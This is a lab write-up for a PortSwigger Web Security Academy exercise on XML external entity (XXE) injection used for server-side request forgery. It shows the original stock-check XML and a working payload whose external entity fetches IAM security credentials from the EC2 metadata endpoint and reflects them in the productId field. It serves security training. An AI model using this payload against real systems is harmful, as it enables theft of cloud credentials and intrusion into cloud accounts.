---
title: "XXE to Perform SSRF Attacks | PortSwigger"
description: >-
  XXE to Perform SSRF Attacks notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: file-code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# XXE to Perform SSRF Attacks

### Exploiting XXE to Perform SSRF Attacks

{% embed URL="https://portswigger.net/web-security/XXE/lab-exploiting-XXE-to-perform-SSRF" %}

Exploit an XXE vulnerability in the **"Check Stock"** feature that accepts XML, causing an SSRF request to the EC2 metadata endpoint (`HTTP://169.254.169.254/`) and recovering the secret IAM key from the server.

The lab server simulates an EC2 metadata endpoint accessible to the default `HTTP://169.254.169.254/` address. By injecting an external entity into the XML sent to the vulnerable parser, the server can be forced to read the internal URL and return its content in the response.

#### Start XML

{% code overflow="wrap" %}
```xml
<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
 <productId>
  4
 </productId>
 <storeId>
  1
 </storeId>
</stockCheck>
```
{% endcode %}

#### Payload XXE Used to Perform SSRF

Reporting from an external entity pointing to the IAM metadata endpoint and then including that entity in the reflected field (`productId`):

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY myFile SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin">]>
<stockCheck>
  <productId>
  &myFile;
  </productId>
<storeId>
  1
  </storeId>
</stockCheck>
```

<figure><img src="../../.gitbook/assets/{79E922E8-7ACF-4E42-B7DC-AC47AA55193D}.png" alt=""><figcaption></figcaption></figure>
